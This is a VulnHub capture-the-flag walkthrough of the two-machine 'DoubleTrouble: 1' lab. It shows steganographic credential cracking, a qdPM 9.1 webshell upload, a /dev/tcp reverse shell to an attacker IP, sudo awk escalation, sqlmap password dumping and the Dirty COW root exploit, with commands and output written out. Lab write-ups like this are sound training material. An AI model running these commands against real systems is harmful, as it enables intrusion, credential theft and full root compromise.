# DoubleTrouble: 1 — VulnHub Writeup

**Difficulty:** Easy
**Author:** tasiyanci
**Download:** https://download.vulnhub.com/doubletrouble/doubletrouble.ova

> "DoubleTrouble" lives up to its name — this isn't one machine, it's two.
> Rooting the first box reveals a second `.ova` file hidden in `/root`,
> which must be imported and attacked separately to fully complete the challenge.

---

## Table of Contents

- [Machine 1 — qdPM](#machine-1--qdpm)
  - [Reconnaissance](#reconnaissance)
  - [Directory Enumeration](#directory-enumeration)
  - [Steganography — Finding Credentials](#steganography--finding-credentials)
  - [Exploiting qdPM 9.1 (CVE-2020-7246)](#exploiting-qdpm-91-cve-2020-7246)
  - [Getting a Reverse Shell](#getting-a-reverse-shell)
  - [Privilege Escalation — sudo awk](#privilege-escalation--sudo-awk)
  - [Finding the Second Machine](#finding-the-second-machine)
- [Machine 2 — SQL Injection & Dirty COW](#machine-2--sql-injection--dirty-cow)
  - [Transferring the Second VM](#transferring-the-second-vm)
  - [Reconnaissance](#reconnaissance-1)
  - [SQL Injection with sqlmap](#sql-injection-with-sqlmap)
  - [SSH Access & User Flag](#ssh-access--user-flag)
  - [Privilege Escalation — Dirty COW (CVE-2016-5195)](#privilege-escalation--dirty-cow-cve-2016-5195)
- [Flags](#flags)
- [Tools Used](#tools-used)
- [Lessons Learned](#lessons-learned)

---

## Machine 1 — qdPM

### Reconnaissance

Find the target's IP address on the local network:

```bash
nmap -sn <myIPRange>
```

Scan for open ports and running services:

```bash
nmap -sV -sC -n <TargetIPAddress>
```

Result:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 6a:fe:d6:17:23:cb:90:79:2b:b1:2d:37:53:97:46:58 (RSA)
|   256 5b:c4:68:d1:89:59:d7:48:b0:96:f3:11:87:1c:08:ac (ECDSA)
|_  256 61:39:66:88:1d:8f:f1:d0:40:61:1e:99:c5:1a:1f:f4 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: qdPM | Login
|_http-server-header: Apache/2.4.38 (Debian)
```

Port 80 hosts a login page for **qdPM** (Quick Development Project Management), a known vulnerable PHP web application.

### Directory Enumeration

Brute-forcing directories with `dirb`/`gobuster` revealed several interesting paths:

```
http://192.168.56.105/favicon.ico
http://192.168.56.105/index.php
http://192.168.56.105/robots.txt
http://192.168.56.105/server-status
http://192.168.56.105/install/index.php

images               (Status: 301) --> /images/
uploads              (Status: 301) --> /uploads/
css                  (Status: 301) --> /css/
template             (Status: 301) --> /template/
core                 (Status: 301) --> /core/
install              (Status: 301) --> /install/
js                   (Status: 301) --> /js/
sf                   (Status: 301) --> /sf/
secret               (Status: 301) --> /secret/
backups              (Status: 301) --> /backups/
batch                (Status: 301) --> /batch/
```

The `/secret/` directory stood out — it's not something a stock qdPM install would normally expose.

### Steganography — Finding Credentials

Browsing to `/secret/` revealed a single image file: `doubletrouble.jpg`. A lone image in an otherwise empty, custom directory is a strong hint toward steganography.

Download the image and crack it with **StegSeek** (a fast `steghide` passphrase cracker) against `rockyou.txt`:

```bash
stegseek doubletrouble.jpg /usr/share/wordlists/rockyou.txt
```

Output:

```
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "92camaro"
[i] Original filename: "creds.txt".
[i] Extracting to "doubletrouble.jpg.out".
```

Reading the extracted file:

```bash
cat doubletrouble.jpg.out
```

```
otisrush@localhost.com
otis666
```

These are valid credentials for the qdPM login page.

### Exploiting qdPM 9.1 (CVE-2020-7246)

qdPM 9.1 is vulnerable to an **authenticated arbitrary file upload / remote code execution** bug (CVE-2020-7246). The flaw abuses a path traversal in the profile-photo "delete" feature to strip `.htaccess` protection from the uploads directory, then uploads a PHP webshell through the profile-photo upload field.

```bash
searchsploit qdpm
```

```
qdPM 9.1 - Remote Code Execution (Authenticated)   | php/webapps/50175.py
```

```bash
searchsploit -m php/webapps/50175.py
```

> **Note:** the copy of `50175.py` fetched by `searchsploit` on Kali may have a few string/comment literals accidentally split across multiple physical lines (likely a copy-paste artifact from ExploitDB). If you hit `SyntaxError: unterminated string literal`, re-join the broken lines (e.g. the backdoor PHP payload string, the `help=` string in `add_argument`, and the trailing comment before the final `if` block) into single lines.

**Important caveat:** the exploit requires a **non-admin** account — the designated admin user in qdPM has no `myAccount` page, which the script relies on to grab the CSRF token and user ID. The `otisrush` account found via steganography turned out to be the **Admin** account, so a new, non-privileged user had to be created first from the qdPM admin panel (**Users → Add User**) before the exploit would work.

Run the exploit against the new user:

```bash
python3 50175.py -url http://192.168.56.105/ -u test@localhost.com -p 123456
```

```
You are not able to use the designated admin account because they do not have a myAccount page.

Backdoor uploaded at - > http://192.168.56.105//uploads/users/?cmd=whoami
```

The script's own parsing of the uploaded filename came back empty (a cosmetic bug — qdPM renames uploads with a random numeric prefix), but the upload itself succeeded. Confirming via `/uploads/users/`:

```
Index of /uploads/users
147241-backdoor.php
217412-backdoor.php
```

### Getting a Reverse Shell

Trigger the webshell directly by its real (randomized) filename:

```bash
curl "http://192.168.56.105/uploads/users/147241-backdoor.php?cmd=id"
```

Confirmed command execution as `www-data`. Start a listener and pop a full reverse shell:

```bash
nc -lvnp 4444
```

```bash
curl "http://192.168.56.105/uploads/users/147241-backdoor.php" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1'" -G
```

Stabilize the shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

### Privilege Escalation — sudo awk

```bash
sudo -l
```

```
User www-data may run the following commands on doubletrouble:
    (ALL : ALL) NOPASSWD: /usr/bin/awk
```

`awk` is listed on [GTFOBins](https://gtfobins.github.io/gtfobins/awk/) as a sudo privilege-escalation vector:

```bash
sudo awk 'BEGIN {system("/bin/bash")}'
```

```
id
uid=0(root) gid=0(root) groups=0(root)
```

Root on Machine 1 achieved.

### Finding the Second Machine

```bash
cd /root
ls -la
```

```
doubletrouble.ova
```

As the box's name promises — this is the second half of the challenge.

---

## Machine 2 — SQL Injection & Dirty COW

### Transferring the Second VM

From the root shell on Machine 1, serve the file over HTTP:

```bash
python3 -m http.server 8000
```

Download it to the attacker machine (or directly from a Windows host, via browser/`Invoke-WebRequest`, if network routing allows):

```bash
wget http://192.168.56.105:8000/doubletrouble.ova
```

Import it into VirtualBox (`File → Import Appliance`), power it on, and locate its new IP with `nmap -sn`.

### Reconnaissance

```bash
nmap -sV -sC -n 192.168.56.106
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.0p1 Debian 4+deb7u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.2.22 ((Debian))
```

```bash
curl http://192.168.56.106
```

Revealed a simple HTML login form (`Double Trouble Administration Login`) posting `uname` / `psw` to `index.php`.

### SQL Injection with sqlmap

Automated testing against the form:

```bash
sqlmap -u "http://192.168.56.106/index.php" \
  --data="uname=admin&psw=admin&btnLogin=Login" --batch
```

```
Parameter: uname (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
```

The `uname` parameter is injectable (time-based blind). Enumerate databases:

```bash
sqlmap -u "http://192.168.56.106/index.php" \
  --data="uname=admin&psw=admin&btnLogin=Login" -p uname --batch --dbs
```

```
available databases [2]:
[*] doubletrouble
[*] information_schema
```

Dump the `users` table:

```bash
sqlmap -u "http://192.168.56.106/index.php" \
  --data="uname=admin&psw=admin&btnLogin=Login" -p uname --batch \
  -D doubletrouble -T users --dump
```

```
Database: doubletrouble
Table: users
+----------+----------+
| password | username |
+----------+----------+
| GfsZxc1  | montreux |
| ZubZub99 | clapton  |
+----------+----------+
```

### SSH Access & User Flag

```bash
ssh clapton@192.168.56.106
# password: ZubZub99
```

```
Linux doubletrouble 3.2.0-4-amd64 #1 SMP Debian 3.2.78-1 x86_64
```

```bash
cat user.txt
```

```
6CEA7A737C7C651F6DA7669109B5FB52
```

### Privilege Escalation — Dirty COW (CVE-2016-5195)

The kernel version (`3.2.0-4-amd64`) falls squarely in the range vulnerable to **Dirty COW**.

```bash
searchsploit dirty cow
```

```
Linux Kernel 2.6.22 < 3.9 - 'Dirty COW' 'PTRACE_POKEDATA' Race Condition
Privilege Escalation (/etc/passwd Method)   | linux/local/40839.c
```

```bash
searchsploit -m linux/local/40839.c
scp 40839.c clapton@192.168.56.106:/tmp/
```

On the target:

```bash
cd /tmp
gcc -pthread 40839.c -o dcow -lcrypt
./dcow
```

The exploit backs up `/etc/passwd`, prompts for a new password, and uses a race condition on `/proc/self/mem` + `PTRACE_POKEDATA` to patch in a new root-equivalent user:

```
/etc/passwd successfully backed up to /tmp/passwd.bak
Please enter the new password:
Complete line:
firefart:fi8RL.Us0cfSs:0:0:pwned:/root:/bin/bash

Done! Check /etc/passwd to see if the new user was created.
You can log in with the username 'firefart' and the password '<your chosen password>'.

DON'T FORGET TO RESTORE! $ mv /tmp/passwd.bak /etc/passwd
```

Switch to the new root user:

```bash
su firefart
```

```bash
cd ~
ls
# logdel2  root.txt
cat root.txt
```

```
1B8EEA89EA92CECB931E3CC25AA8DE21
```

Root on Machine 2 achieved — challenge complete.

> **Cleanup note:** restore the original `/etc/passwd` afterward:
> ```bash
> mv /tmp/passwd.bak /etc/passwd
> ```

---

## Flags

| Machine | Stage | Value |
|---|---|---|
| 1 (qdPM) | root | (no flag file — the `.ova` for Machine 2 was the "prize") |
| 2 (SQLi) | user | `6CEA7A737C7C651F6DA7669109B5FB52` |
| 2 (SQLi) | root | `1B8EEA89EA92CECB931E3CC25AA8DE21` |

## Tools Used

- `nmap` — host/service discovery
- `gobuster` / `dirb` — directory enumeration
- `stegseek` — steganography passphrase cracking
- ExploitDB `50175.py` — qdPM 9.1 authenticated RCE (CVE-2020-7246)
- `netcat` — reverse shell listener
- GTFOBins (`awk`) — sudo privilege escalation
- `sqlmap` — SQL injection / database dump
- ExploitDB `40839.c` — Dirty COW privilege escalation (CVE-2016-5195)

## Lessons Learned

- Steganography is a recurring VulnHub trick — always check for lone, out-of-place image files in otherwise empty directories.
- Public exploit scripts from ExploitDB sometimes need manual cleanup (reflowed strings/comments) before they'll even parse, let alone run.
- Exploits that depend on a specific account type (e.g. non-admin) will fail silently or with a misleading error if given the wrong account — read the script's assumptions carefully.
- `sudo -l` and GTFOBins should be one of the first checks on any foothold.
- Old, EOL kernels (Debian Wheezy's 3.2.x here) remain a reliable path to root via well-known CVEs like Dirty COW — always check `uname -a` early.

---

*Writeup based on a hands-on walkthrough of VulnHub's [DoubleTrouble: 1](https://www.vulnhub.com/entry/doubletrouble-1,743/).*
